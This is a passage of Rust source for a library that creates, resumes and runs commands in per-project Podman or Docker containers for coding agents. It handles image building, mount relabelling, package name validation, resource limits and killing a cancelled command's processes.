//! Podman or Docker containers for coding agents: one per project, started,
//! resumed and removed here, with commands run in them.
//!
//! This crate knows nothing about agents, models or terminals, so any agent
//! harness can use it. What differs between callers (names, images, extra
//! mounts, first-start setup) is a [`Profile`]. Progress messages go to a
//! caller-supplied callback instead of stdout.
use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};
use std::time::Duration;

use tokio::io::AsyncReadExt;

pub mod bake;
pub mod check;
pub mod devcontainer;
pub mod env;
pub mod mcp;
pub mod runtimes;
pub mod spawn;
pub mod trace;
use trace::{report, Step};
pub use runtimes::InstallReport;
use tokio_util::sync::CancellationToken;

/// Urithiru's base image: Debian trixie-slim, packages from a pinned archive
/// snapshot, and a checksummed mise. Profiles build on it unless they name
/// another base.
pub const BASE_CONTAINERFILE: &str = include_str!("../images/base.Containerfile");

/// Repository Urithiru's base image is tagged in: `urithiru-base:<hash>`.
pub const BASE_REPO: &str = "urithiru-base";

/// Where the project is mounted inside the container.
pub const WORKDIR: &str = "/workspace";

/// The container engine the commands go to. Their command lines agree on
/// almost everything Urithiru uses; [`Engine`]'s methods hold the rest.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Engine {
    Podman,
    Docker,
}

impl Engine {
    /// The command, as found on `PATH`. Docker also covers OrbStack, Colima
    /// and Rancher Desktop, which provide a `docker` command.
    pub fn binary(self) -> &'static str {
        match self {
            Engine::Podman => "podman",
            Engine::Docker => "docker",
        }
    }

    /// `"podman"`, `"docker"`; anything else (`"auto"`, `""`) is `None`.
    pub fn parse(s: &str) -> Option<Engine> {
        match s.trim().to_ascii_lowercase().as_str() {
            "podman" => Some(Engine::Podman),
            "docker" => Some(Engine::Docker),
            _ => None,
        }
    }

    /// The engine to use when none is chosen: `URITHIRU_ENGINE` if set,
    /// else the first of Podman and Docker that is running, else the first
    /// installed (so its own error says what to start), else Podman.
    /// Worked out once per process.
    pub fn detect() -> Engine {
        static DETECTED: std::sync::OnceLock<Engine> = std::sync::OnceLock::new();
        *DETECTED.get_or_init(|| {
            if let Some(e) = std::env::var("URITHIRU_ENGINE").ok().as_deref().and_then(Engine::parse) {
                return e;
            }
            let all = [Engine::Podman, Engine::Docker];
            let probe = |e: Engine, args: &[&str]| {
                spawn::close_inherited(&mut Command::new(e.binary()))
                    .args(args)
                    .stdin(Stdio::null())
                    .stdout(Stdio::null())
                    .stderr(Stdio::null())
                    .status()
                    .is_ok_and(|s| s.success())
            };
            all.into_iter()
                .find(|&e| probe(e, &["info"]))
                .or_else(|| all.into_iter().find(|&e| probe(e, &["--version"])))
                .unwrap_or(Engine::Podman)
        })
    }

    /// `info` format printing the memory in bytes and the CPUs the engine
    /// has: its VM's on macOS and Windows, the host's on Linux.
    fn capacity_format(self) -> &'static str {
        match self {
            Engine::Podman => "{{.Host.MemTotal}} {{.Host.CPUs}}",
            Engine::Docker => "{{.MemTotal}} {{.NCPU}}",
        }
    }

    /// `info` format printing the architecture containers run on.
    fn arch_format(self) -> &'static str {
        match self {
            Engine::Podman => "{{.Host.Arch}}",
            Engine::Docker => "{{.Architecture}}",
        }
    }

    /// `stats --no-stream` arguments printing JSON. Podman prints an array;
    /// Docker prints one object per line.
    fn stats_format(self) -> &'static str {
        match self {
            Engine::Podman => "json",
            Engine::Docker => "{{json .}}",
        }
    }
}

impl std::fmt::Display for Engine {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(self.binary())
    }
}

/// The `timeout` argument that bounds a command inside the container: a
/// little past the host's own limit, so the host normally reports it first.
fn in_container_limit(timeout: Duration) -> String {
    format!("{}s", timeout.as_secs() + 2)
}

/// Container name for a project: `<prefix>-<hash>`, where the hash is the
/// first 10 hex characters of SHA-256 of the project path's bytes (P6).
/// Each project gets its own container. The bytes are the path's own, not
/// a UTF-8 rendering of them, so two paths that aren't valid UTF-8 can't
/// collapse to one name.
pub fn name_for(prefix: &str, project_dir: &Path) -> String {
    use sha2::{Digest, Sha256};
    use std::os::unix::ffi::OsStrExt;
    let digest = Sha256::digest(project_dir.as_os_str().as_bytes());
    let first: [u8; 5] = [digest[0], digest[1], digest[2], digest[3], digest[4]];
    let hash: String = urithiru_core::hex10(&first).iter().map(|&b| b as char).collect();
    format!("{prefix}-{hash}")
}

/// A host path mounted into the container.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Mount {
    pub host: PathBuf,
    pub container: String,
    pub read_only: bool,
    /// How the host files are labelled for SELinux, on hosts that enforce
    /// it. Elsewhere it has no effect.
    pub relabel: Relabel,
}

/// SELinux relabelling of a mount's host files (`:z` / `:Z`). On a host
/// enforcing SELinux, a container can't read a bind mount whose files
/// aren't labelled for containers, whatever their owner. Relabelling
/// changes the files' labels on the host, so it belongs only on
/// directories dedicated to containers: never on a home directory or
/// `~/.ssh`, whose labels the host's own tools rely on.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum Relabel {
    /// Leave the labels alone. Inside the project, the project's own
    /// relabel already covers it; outside, the container may be refused.
    #[default]
    None,
    /// `:z`, a label any container may use.
    Shared,
    /// `:Z`, a label private to this container.
    Private,
}

impl Mount {
    pub fn read_only(host: impl Into<PathBuf>, container: impl Into<String>) -> Self {
        Mount { host: host.into(), container: container.into(), read_only: true, relabel: Relabel::None }
    }

    pub fn read_write(host: impl Into<PathBuf>, container: impl Into<String>) -> Self {
        Mount { host: host.into(), container: container.into(), read_only: false, relabel: Relabel::None }
    }

    /// The same mount, relabelled this way on SELinux hosts.
    pub fn relabel(mut self, relabel: Relabel) -> Self {
        self.relabel = relabel;
        self
    }

    /// The `-v` argument; with `selinux`, the relabel option too.
    fn arg(&self, selinux: bool) -> String {
        let mode = if self.read_only { "ro" } else { "rw" };
        let label = match (selinux, self.relabel) {
            (true, Relabel::Shared) => ",z",
            (true, Relabel::Private) => ",Z",
            _ => "",
        };
        format!("{}:{}:{mode}{label}", self.host.to_string_lossy(), self.container)
    }
}

/// Whether this machine enforces SELinux (Fedora, RHEL and the like), in
/// which case bind mounts need relabelling. `URITHIRU_SELINUX=1` or `0`
/// overrides the check, for an engine on another host or for tests.
/// Podman's VM on macOS doesn't count: its shared folders are labelled
/// for containers already.
pub fn selinux_enforcing() -> bool {
    match std::env::var("URITHIRU_SELINUX").ok().as_deref().map(str::trim) {
        Some("1") => return true,
        Some("0") => return false,
        _ => {}
    }
    cfg!(target_os = "linux")
        && std::fs::read_to_string("/sys/fs/selinux/enforce").is_ok_and(|s| s.trim() == "1")
}

/// What one caller's containers look like: their names, images, mounts and
/// setup. The project itself is always mounted read-write at [`WORKDIR`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Profile {
    /// Containers are named `<prefix>-<hash of the project path>`.
    pub name_prefix: String,
    /// Image to build on. `None` (the default) is Urithiru's own base,
    /// built from [`BASE_CONTAINERFILE`].
    pub base_image: Option<String>,
    /// Repository the profile's image is tagged in, as `<repo>:<hash>`.
    /// The hash covers the base, `setup` and the architecture, so a change
    /// to any of them builds a new image.
    pub image_repo: String,
    /// Shell command (run with bash) that installs the profile's tools. It
    /// is one `RUN` step of the profile's image, built once and reused.
    pub setup: Option<String>,
    /// Mounted besides the project, in this order (a mount inside
    /// `/workspace` lays over the project's copy).
    pub mounts: Vec<Mount>,
    /// `NAME=value` variables set in the container.
    pub env: Vec<String>,
    /// Shell commands run after every start or resume. A failure is ignored.
    pub after_start: Vec<String>,
    /// Label that records the options a container was started with.
    pub options_label: String,
    /// File holding the id of the container last started for the project.
    /// A container whose id differs is someone else's leftover and is
    /// recreated.
    pub marker: PathBuf,
    /// An older container name to remove when its `/workspace` is this
    /// project (from before per-project names).
    pub legacy_name: Option<String>,
    /// Install the runtimes the project declares (`.nvmrc`, `mise.toml`,
    /// `go.mod`...) into the shared volume and mount it, read-only. On by
    /// default; only with Urithiru's own base, which carries mise.
    pub runtimes: bool,
    /// Debian packages the project needs (`libpq-dev`, `protobuf-compiler`),
    /// installed with apt as one layer on top of the profile's image. The
    /// base's apt sources are a pinned snapshot, so a list always gives the
    /// same packages. Projects asking for the same list share the image.
    pub packages: Vec<String>,
    /// The repo's devcontainer.json ([`devcontainer::load`]). Its image or
    /// Dockerfile becomes the base, its Features a layer on it, and its
    /// lifecycle commands run in the container. Used only when it needs no
    /// trust (a plain image) or `devcontainer_trusted` is set; otherwise
    /// Urithiru's own base is used and the start says why.
    pub devcontainer: Option<devcontainer::Devcontainer>,
    /// The caller's user has trusted this devcontainer.json (its
    /// [`devcontainer::Devcontainer::fingerprint`]).
    pub devcontainer_trusted: bool,
    /// Run this image as it is, such as a baked one ([`Container::bake`]):
    /// nothing is built and the runtimes volume isn't mounted, since a baked
    /// image carries its runtimes.
    pub image_override: Option<String>,
}

impl Profile {
    /// The devcontainer in use, if any: present, and needing no trust or
    /// trusted.
    pub fn active_devcontainer(&self) -> Option<&devcontainer::Devcontainer> {
        self.devcontainer.as_ref().filter(|d| self.devcontainer_trusted || !d.needs_trust())
    }
}

impl Profile {
    /// A profile with the default image and no setup or extra mounts.
    pub fn new(name_prefix: impl Into<String>, marker: impl Into<PathBuf>) -> Self {
        let name_prefix = name_prefix.into();
        Profile {
            base_image: None,
            image_repo: format!("{name_prefix}-ready"),
            options_label: format!("{name_prefix}.options"),
            name_prefix,
            setup: None,
            mounts: Vec::new(),
            env: Vec::new(),
            after_start: Vec::new(),
            marker: marker.into(),
            legacy_name: None,
            runtimes: true,
            packages: Vec::new(),
            devcontainer: None,
            devcontainer_trusted: false,
            image_override: None,
        }
    }
}

/// Quote `s` for a POSIX shell.
pub fn shell_quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', "'\\''"))
}

/// First 12 hex characters of SHA-256 over `parts`, each length-prefixed so
/// no two lists of parts hash alike.
fn input_hash(parts: &[&str]) -> String {
    use sha2::{Digest, Sha256};
    let mut h = Sha256::new();
    for p in parts {
        h.update((p.len() as u64).to_le_bytes());
        h.update(p.as_bytes());
    }
    hex::encode(h.finalize())[..12].to_string()
}

/// `aarch64` and `x86_64` (Docker's names) as Debian's `arm64` and `amd64`
/// (Podman's).
fn normalize_arch(arch: &str) -> String {
    match arch.trim() {
        "aarch64" | "arm64" => "arm64".into(),
        "x86_64" | "amd64" => "amd64".into(),
        other => other.to_string(),
    }
}

/// The uid and gid owning `dir`.
fn project_owner(dir: &Path) -> Option<(u32, u32)> {
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt;
        std::fs::metadata(dir).ok().map(|m| (m.uid(), m.gid()))
    }
    #[cfg(not(unix))]
    {
        let _ = dir;
        None
    }
}

/// Urithiru's base image on `arch`.
pub fn base_tag(arch: &str) -> String {
    format!("{BASE_REPO}:{}", input_hash(&["base", BASE_CONTAINERFILE, arch]))
}

/// The container's main process: it only keeps the container running, and
/// exits at once when the container is stopped. Commands run with `exec`.
/// Not an interactive shell: that would read the image's startup files
/// (`/etc/bash.bashrc`) on every start, which can change the container
/// under commands run at the same moment. nvm's setup, for one, removes
/// and recreates the link that puts node on `PATH`, so a
/// `postCreateCommand` run right after start couldn't find node.
pub const KEEPALIVE: [&str; 3] = ["/bin/sh", "-c", "trap 'exit 0' TERM INT; while :; do sleep 3600 & wait $!; done"];

/// One image to build: its tag and Containerfile.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ImageStep {
    pub tag: String,
    /// The Containerfile, for [`StepBuild::Text`] steps.
    pub containerfile: String,
    pub build: StepBuild,
}

/// How a step is built.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum StepBuild {
    /// From `containerfile`, with an empty context.
    Text,
    /// A devcontainer's Dockerfile, in its own context.
    Dockerfile { file: PathBuf, context: PathBuf, args: std::collections::BTreeMap<String, String>, target: Option<String> },
    /// A devcontainer's Features on `base`, fetched at build time.
    Features { base: String, features: Vec<devcontainer::Feature>, dir: PathBuf },
}

/// What a profile runs from on `arch`: the image and, in build order, the
/// images to build if missing. Pure, so the tags can be checked without an
/// engine.
pub fn image_plan(profile: &Profile, arch: &str) -> (String, Vec<ImageStep>) {
    if let Some(img) = &profile.image_override {
        return (img.clone(), Vec::new());
    }
    let mut steps = Vec::new();
    let base = if let Some(dc) = profile.active_devcontainer() {
        devcontainer_steps(profile, dc, arch, &mut steps)
    } else {
        match &profile.base_image {
        Some(img) => img.clone(),
        None => {
            let tag = base_tag(arch);
            steps.push(ImageStep { tag: tag.clone(), containerfile: BASE_CONTAINERFILE.to_string(), build: StepBuild::Text });
            tag
        }
        }
    };
    let mut image = base;
    if let Some(setup) = &profile.setup {
        let tag = format!("{}:{}", profile.image_repo, input_hash(&["layer", &image, setup, arch]));
        // The exec form with a JSON string runs the script exactly as
        // written, newlines and quotes included.
        let containerfile = format!(
            "FROM {image}\nRUN [\"/bin/bash\", \"-c\", {}]\n",
            serde_json::Value::String(format!("set -e\n{setup}"))
        );
        steps.push(ImageStep { tag: tag.clone(), containerfile, build: StepBuild::Text });
        image = tag;
    }
    let packages = normalized_packages(&profile.packages);
    if !packages.is_empty() {
        let mut parts = vec!["packages", image.as_str(), arch];
        parts.extend(packages.iter().map(String::as_str));
        let tag = format!("{}:{}", profile.image_repo, input_hash(&parts));
        // The names are arguments, not shell: `--` ends apt's options, and
        // each name has passed `check_packages`.
        let mut run = vec![
            "/bin/bash".to_string(),
            "-c".to_string(),
            "set -e; export DEBIAN_FRONTEND=noninteractive; apt-get update; \
             apt-get install -y --no-install-recommends -- \"$@\"; rm -rf /var/lib/apt/lists/*"
                .to_string(),
            "packages".to_string(),
        ];
        run.extend(packages);
        let containerfile = format!("FROM {image}\nRUN {}\n", serde_json::Value::from(run));
        steps.push(ImageStep { tag: tag.clone(), containerfile, build: StepBuild::Text });
        image = tag;
    }
    (image, steps)
}

/// The steps for a devcontainer's base and Features; returns the image the
/// profile's own layers go on.
fn devcontainer_steps(profile: &Profile, dc: &devcontainer::Devcontainer, arch: &str, steps: &mut Vec<ImageStep>) -> String {
    let repo = format!("{}-devcontainer", profile.image_repo);
    let mut base = match &dc.source {
        devcontainer::Source::Image(img) => img.clone(),
        devcontainer::Source::Dockerfile { file, context, text, args, target } => {
            let ctx = context.to_string_lossy();
            let mut parts = vec!["dockerfile", text.as_str(), arch, ctx.as_ref(), target.as_deref().unwrap_or("")];
            let kv: Vec<String> = args.iter().map(|(k, v)| format!("{k}={v}")).collect();
            parts.extend(kv.iter().map(String::as_str));
            let tag = format!("{repo}:{}", input_hash(&parts));
            steps.push(ImageStep {
                tag: tag.clone(),
                containerfile: String::new(),
                build: StepBuild::Dockerfile { file: file.clone(), context: context.clone(), args: args.clone(), target: target.clone() },
            });
            tag
        }
    };
    if !dc.features.is_empty() {
        let mut parts: Vec<String> = vec!["features".into(), base.clone(), arch.into()];
        for f in &dc.features {
            parts.push(f.reference.clone());
            parts.push(format!("{:?}", f.pin));
            parts.extend(f.options.iter().map(|(k, v)| format!("{k}={v}")));
            if devcontainer::is_local(&f.reference) {
                // A local Feature's content is in the fingerprint.
                parts.push(dc.fingerprint.clone());
            }
        }
        let refs: Vec<&str> = parts.iter().map(String::as_str).collect();
        let tag = format!("{repo}:{}", input_hash(&refs));
        steps.push(ImageStep {
            tag: tag.clone(),
            containerfile: String::new(),
            build: StepBuild::Features {
                base: base.clone(),
                features: dc.features.clone(),
                dir: dc.file.parent().map(Path::to_path_buf).unwrap_or_default(),
            },
        });
        base = tag;
    }
    base
}

/// A profile's package list, sorted and without repeats, so the order it
/// was written in doesn't change the image.
fn normalized_packages(packages: &[String]) -> Vec<String> {
    let mut v: Vec<String> = packages.iter().map(|p| p.trim().to_string()).filter(|p| !p.is_empty()).collect();
    v.sort();
    v.dedup();
    v
}

/// Whether `name` is a Debian package name, optionally with a version
/// (`libpq-dev`, `protobuf-compiler=3.21.12-11`): lowercase letters,
/// digits and `+ - .`, starting with a letter or digit. Anything else (an
/// apt option such as `-o...`, a path, shell) is refused.
pub fn is_package_name(name: &str) -> bool {
    let (pkg, version) = match name.split_once('=') {
        Some((p, v)) => (p, Some(v)),
        None => (name, None),
    };
    let pkg_ok = pkg.len() >= 2
        && pkg.starts_with(|c: char| c.is_ascii_lowercase() || c.is_ascii_digit())
        && pkg.chars().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || "+-.".contains(c));
    let version_ok = version.is_none_or(|v| {
        !v.is_empty()
            && v.starts_with(|c: char| c.is_ascii_digit())
            && v.chars().all(|c| c.is_ascii_alphanumeric() || ".+~:-".contains(c))
    });
    pkg_ok && version_ok
}

/// The names in `packages` that aren't Debian package names.
pub fn check_packages(packages: &[String]) -> Result<(), String> {
    let bad: Vec<&str> = packages.iter().map(|p| p.trim()).filter(|p| !p.is_empty() && !is_package_name(p)).collect();
    if bad.is_empty() {
        Ok(())
    } else {
        Err(format!("not Debian package names: {}", bad.join(", ")))
    }
}

/// Captured output of a finished command.
#[derive(Debug, Clone)]
pub struct ExecOutput {
    pub stdout: String,
    pub stderr: String,
    /// Exit code, or None if the process was killed by a signal.
    pub code: Option<i32>,
    /// Processes the memory limit killed while this command ran (P10): 0
    /// when that can't be told. Commands running at once may all count the
    /// same kill.
    pub oom_kills: u64,
}

impl ExecOutput {
    pub fn success(&self) -> bool {
        self.code == Some(0)
    }

    /// `Error (Exit N): <stdout>\n<stderr>`, skipping empty streams.
    pub fn error_text(&self) -> String {
        let parts: Vec<&str> = [self.stdout.trim(), self.stderr.trim()]
            .into_iter()
            .filter(|s| !s.is_empty())
            .collect();
        format!("Error (Exit {}): {}", self.code.unwrap_or(-1), parts.join("\n"))
    }

    fn from_output(out: Output) -> Self {
        ExecOutput {
            stdout: String::from_utf8_lossy(&out.stdout).into_owned(),
            stderr: String::from_utf8_lossy(&out.stderr).into_owned(),
            code: out.status.code(),
            oom_kills: 0,
        }
    }
}

/// Why an async exec did not produce output.
#[derive(Debug)]
pub enum ExecError {
    Spawn(std::io::Error),
    Wait(std::io::Error),
    TimedOut(Duration),
    Cancelled,
}

impl std::fmt::Display for ExecError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            ExecError::Spawn(e) => write!(f, "failed to start the container engine: {e}"),
            ExecError::Wait(e) => write!(f, "process wait failed: {e}"),
            ExecError::TimedOut(d) => write!(f, "command timed out after {}s", d.as_secs()),
            ExecError::Cancelled => write!(f, "cancelled by user"),
        }
    }
}

impl std::error::Error for ExecError {}

/// CPU and memory snapshot from `stats`.
#[derive(Debug, Clone, Default)]
pub struct ContainerStats {
    pub cpu_percent: f64,
    pub mem_usage_mb: f64,
    pub mem_limit_mb: f64,
}

/// One project's container.
#[derive(Debug, Clone)]
pub struct Container {
    name: String,
    project_dir: PathBuf,
    profile: std::sync::Arc<Profile>,
    /// The engine chosen, or `None` for [`Engine::detect`].
    engine: Option<Engine>,
    /// Its command, when not the usual one on `PATH`.
    bin: Option<PathBuf>,
    /// Whether to relabel mounts for SELinux; `None` checks this machine.
    selinux: Option<bool>,
    /// Where the project is mounted inside the container.
    workdir: String,
    options: ContainerOptions,
    /// Held while starting or recovering the container, so two sessions
    /// sharing it don't both recreate it (one `rm -f`-ing the other's).
    lifecycle: std::sync::Arc<std::sync::Mutex<()>>,
    /// The shared session lock (`<marker>.session`), held from a successful
    /// start until the last clone is dropped or the process exits. While any
    /// client holds it, no other client's start removes the container (P1).
    session: std::sync::Arc<std::sync::Mutex<Option<std::fs::File>>>,
    /// Worked out from `options` and podman on first use.
    resources: std::sync::Arc<std::sync::OnceLock<Resources>>,
    /// The `(uid, gid)` commands run as, or `None` for root. Worked out on
    /// first use.
    host_user: std::sync::Arc<std::sync::OnceLock<Option<(u32, u32)>>>,
    /// Out-of-memory kills counted just after this client's latest start
    /// (`u64::MAX` if unknown): kills up to then are no command's (P10).
    oom_seen: std::sync::Arc<std::sync::atomic::AtomicU64>,
    /// Why the project's `urithiru.toml` couldn't be used, if it couldn't.
    spec_error: Option<String>,
}

/// Counter in each exec's environment, so the processes a command started
/// can be found and stopped.
static EXEC_SEQ: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);

/// The variable that marks an exec's processes.
pub const EXEC_TAG: &str = "URITHIRU_EXEC";

fn new_exec_tag() -> String {
    let n = EXEC_SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.subsec_nanos())
        .unwrap_or(0);
    format!("{}-{n}-{nanos}", std::process::id())
}

/// The argv prefix that runs [`exec_wrapper`] around the command.
fn wrapped_exec() -> [String; 4] {
    ["/bin/sh".into(), "-c".into(), exec_wrapper(), "urithiru-exec".into()]
}

/// Where a cancelled exec's tombstone goes in the container, by tag.
const TOMBSTONE_PREFIX: &str = "/tmp/.urithiru-cancelled.";

/// What the wrapper writes last on stderr: `URITHIRU_OOM:<tag> <start> <end>`.
const OOM_LINE: &str = "URITHIRU_OOM:";

/// Runs every tagged exec's command.
///
/// First it gives up if its exec was already cancelled. This covers an
/// engine that starts the command only after the cleanup has run (P7):
/// either the check comes after the tombstone and the command never runs,
/// or the check came first, so the process already existed when the
/// cleanup scanned and was killed.
///
/// Then it reads the container's out-of-memory kill count just before and
/// just after the command, while its own process is alive, and writes both
/// on a last line of stderr (P10). [`take_oom_line`] removes that line.
fn exec_wrapper() -> String {
    format!(
        "test -e \"{TOMBSTONE_PREFIX}${EXEC_TAG}\" && exit 137; \
         oom() {{ for f in /sys/fs/cgroup/memory.events /sys/fs/cgroup/memory/memory.oom_control; do \
           if [ -r \"$f\" ]; then \
             while read -r k v; do if [ \"$k\" = oom_kill ]; then printf %s \"$v\"; return; fi; done < \"$f\"; \
             return; \
           fi; \
         done; }}; \
         a=$(oom); \"$@\"; rc=$?; b=$(oom); \
         printf '\\n{OOM_LINE}%s %s %s\\n' \"${EXEC_TAG}\" \"$a\" \"$b\" >&2; \
         exit $rc"
    )
}

/// Removes the wrapper's line from `stderr`, with the newline before and
/// after it, and returns the counts it gives (each `None` if it couldn't be
/// read, or there's no line).
fn take_oom_line(stderr: &mut String, tag: &str) -> (Option<u64>, Option<u64>) {
    let marker = format!("\n{OOM_LINE}{tag} ");
    let Some(at) = stderr.rfind(&marker) else { return (None, None) };
    let rest = &stderr[at + marker.len()..];
    let line = rest.find('\n').unwrap_or(rest.len());
    let (start, end) = rest[..line].split_once(' ').unwrap_or(("", ""));
    let counts = (start.parse().ok(), end.parse().ok());
    let through = at + marker.len() + (line + 1).min(rest.len());
    stderr.replace_range(at..through, "");
    counts
}

/// Kills every process whose environment has `URITHIRU_EXEC=<tag>`: all a command
/// started, including ones that left its process group or session (a test
/// harness, `setsid`, a backgrounded server), which `timeout` and killing
/// the podman client both miss.
///
/// It first leaves a tombstone, so a command the engine hasn't started yet
/// never runs (see [`exec_wrapper`]). Then it stops the command's
/// processes before killing them: it scans `/proc`, sending SIGSTOP to each
/// tagged process not already stopped, until a pass finds none running (a
/// process forked during a pass, after the list of pids was read, is found
/// by the next one); then it scans again, sending SIGKILL, until a pass
/// finds none. A stopped process can't fork and keeps its pid, so a command
/// whose every process forks (a fork bomb) can't outrun the scan, as it can
/// a scan that kills at once and frees pids to fork into; under the
/// container's pids limit it runs out of pids (`tests/proc_sim.rs`). A
/// process the kernel can't stop or kill at once (stuck in the kernel)
/// would keep every pass busy, so each phase stops at 1,000 passes; the
/// caller stops waiting after 10 s either way. Tombstones older than an
/// hour are removed.
///
/// The scan kills through a pidfd when the container has a python3 that can
/// ([`pidfd_scan`]), so a pid that's reused during the scan is never hit
/// (P8). Otherwise it falls back to [`shell_scan`], which only narrows that
/// window.
fn kill_tagged_script(tag: &str) -> String {
    format!(
        ": > '{TOMBSTONE_PREFIX}{tag}'; \
         find /tmp -maxdepth 1 -name '.urithiru-cancelled.*' -mmin +60 -delete 2>/dev/null; \
         {} 2>/dev/null || {{ {}; }}; true",
        pidfd_scan(tag),
        shell_scan(tag)
    )
}

/// The scan in Python, signalling through a pidfd: first SIGSTOP to each
/// tagged process until none is running, then SIGKILL to each until none
/// is left. It opens a pidfd for each pid first and only then reads the
/// pid's environment (and, to stop it, its state). A signal sent
/// through the pidfd reaches its process only while that process is alive,
/// and then the environment read before it was that process's own: so only
/// a tagged process is ever killed, even if its pid is freed and reused
/// meanwhile. Exits 3, before killing anything, where pidfds aren't
/// available (Python before 3.9, Linux before 5.3).
const PIDFD_SCAN: &str = r#"import os, signal, sys
try:
    os.close(os.pidfd_open(os.getpid()))
    send = signal.pidfd_send_signal
except (AttributeError, OSError):
    sys.exit(3)
want = sys.argv[1].encode()

def scan(sig):
    found = False
    for name in os.listdir("/proc"):
        if not name.isdigit():
            continue
        try:
            fd = os.pidfd_open(int(name))
        except OSError:
            continue
        try:
            with open("/proc/" + name + "/environ", "rb") as f:
                if want not in f.read().split(b"\0"):
                    continue
            if sig == signal.SIGSTOP:
                with open("/proc/" + name + "/stat", "rb") as f:
                    if f.read().rsplit(b")", 1)[1].split()[0] in (b"T", b"t"):
                        continue
            found = True
            send(fd, sig)
        except (OSError, IndexError):
            pass
        finally:
            os.close(fd)
    return found

for sig in (signal.SIGSTOP, signal.SIGKILL):
    for _ in range(1000):
        if not scan(sig):
            break
"#;

fn pidfd_scan(tag: &str) -> String {
    format!("python3 -c {} {}", shell_quote(PIDFD_SCAN), shell_quote(&format!("{EXEC_TAG}={tag}")))
}

/// The scan in `/bin/sh`, for containers without a usable python3. It reads
/// a process's start time before matching its environment and again just
/// before the kill, and kills only if the two agree. That narrows a pid
/// reuse to the moment between the second read and the kill, but doesn't
/// rule it out (A10).
fn shell_scan(tag: &str) -> String {
    format!(
        "start_of() {{ st=; state=; read -r s 2>/dev/null < \"/proc/$1/stat\" || return 1; \
           s=${{s##*) }}; set -- $s; state=$1; st=${{20}}; [ -n \"$st\" ]; }}; \
         for sig in STOP KILL; do \
           found=1; passes=0; \
           while [ $found = 1 ] && [ $passes -lt 1000 ]; do \
             found=0; passes=$((passes + 1)); \
             for d in /proc/[0-9]*; do \
               p=${{d#/proc/}}; \
               start_of \"$p\" || continue; a=$st; \
               if tr '\\0' '\\n' < \"$d/environ\" 2>/dev/null | grep -qxF '{EXEC_TAG}={tag}'; then \
                 if [ $sig = STOP ]; then case $state in T|t) continue ;; esac; fi; \
                 found=1; \
                 start_of \"$p\" && [ \"$st\" = \"$a\" ] && kill -$sig \"$p\" 2>/dev/null; \
               fi; \
             done; \
           done; \
         done"
    )
}

/// `oom_kill N` from cgroup v2's `memory.events` (or v1's `oom_control`).
fn parse_oom_kills(text: &str) -> Option<u64> {
    text.lines()
        .find_map(|l| l.strip_prefix("oom_kill "))
        .and_then(|n| n.trim().parse().ok())
}

/// Resource limits and network for the container. A container started with
/// other options is recreated.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ContainerOptions {
    /// `--network`: `Some("none")` for no network at all.
    pub network: Option<String>,
    /// `--memory`, as podman takes it (`"4g"`), or `"auto"`: a share of the
    /// memory podman has (the VM's, on macOS and Windows).
    pub memory: String,
    /// `--cpus`, when limited.
    pub cpus: Option<String>,
    /// Which user commands run as.
    pub run_as: RunAs,
}

impl Default for ContainerOptions {
    fn default() -> Self {
        ContainerOptions { network: None, memory: "auto".to_string(), cpus: None, run_as: RunAs::Auto }
    }
}

/// Which user commands in the container run as.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum RunAs {
    /// The host user on rootful Docker on Linux, root everywhere else. On
    /// rootless Podman and Docker, root in the container is already your
    /// own user on the host, and Docker Desktop and OrbStack translate
    /// ownership themselves.
    #[default]
    Auto,
    /// root.
    Root,
    /// The owner of the project directory (its uid and gid), so files the
    /// agent writes stay yours. Commands can't use root: system packages
    /// belong in the profile's `setup`.
    HostUser,
}

impl RunAs {
    /// `"auto"`, `"root"` or `"host"`.
    pub fn parse(s: &str) -> Option<RunAs> {
        match s.trim().to_ascii_lowercase().as_str() {
            "auto" => Some(RunAs::Auto),
            "root" => Some(RunAs::Root),
            "host" => Some(RunAs::HostUser),
            _ => None,
        }
    }
}

/// `HOME` for the host user inside the container.
pub const HOST_USER_HOME: &str = "/home/urithiru";

/// Run as root right after a start, when commands run as `uid:gid`: gives
/// that uid a passwd entry whose home is [`HOST_USER_HOME`] (ssh and others
/// refuse a user without one, and ssh finds `~/.ssh` through it, not through
/// `$HOME`), and a home it owns. An existing entry, such as the one Podman's
/// `keep-id` writes with the working directory as home, gets its home field
/// set. Safe to run again.
fn host_user_setup_script(uid: u32, gid: u32) -> String {
    format!(
        "getent group {gid} >/dev/null || echo 'urithiru:x:{gid}:' >> /etc/group; \
         if getent passwd {uid} >/dev/null; then \
           awk -F: -v OFS=: '$3 == {uid} {{ $6 = \"{HOST_USER_HOME}\" }} 1' /etc/passwd > /etc/passwd.urithiru \
             && cat /etc/passwd.urithiru > /etc/passwd && rm -f /etc/passwd.urithiru; \
         else echo 'urithiru:x:{uid}:{gid}:urithiru:{HOST_USER_HOME}:/bin/bash' >> /etc/passwd; fi; \
         mkdir -p {HOST_USER_HOME} && chown {uid}:{gid} {HOST_USER_HOME}"
    )
}

/// Share of podman's memory an `"auto"` container gets; the rest is left to
/// podman itself and other containers.
const AUTO_MEMORY_SHARE: f64 = 0.75;
/// Memory used when `"auto"` can't ask podman.
const FALLBACK_MEMORY_MB: u64 = 2048;
/// Memory a build job is given room for: about what compiling and linking
/// one crate or test binary takes at its peak.
const MB_PER_JOB: u64 = 1024;

/// What the container gets, worked out from the options and podman's own
/// memory and CPUs.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct Resources {
    /// The `--memory` limit, in MB.
    pub memory_mb: u64,
    /// CPUs the container can use.
    pub cpus: u32,
    /// Parallel build jobs that fit: one per CPU, as many as the memory
    /// allows, at least one.
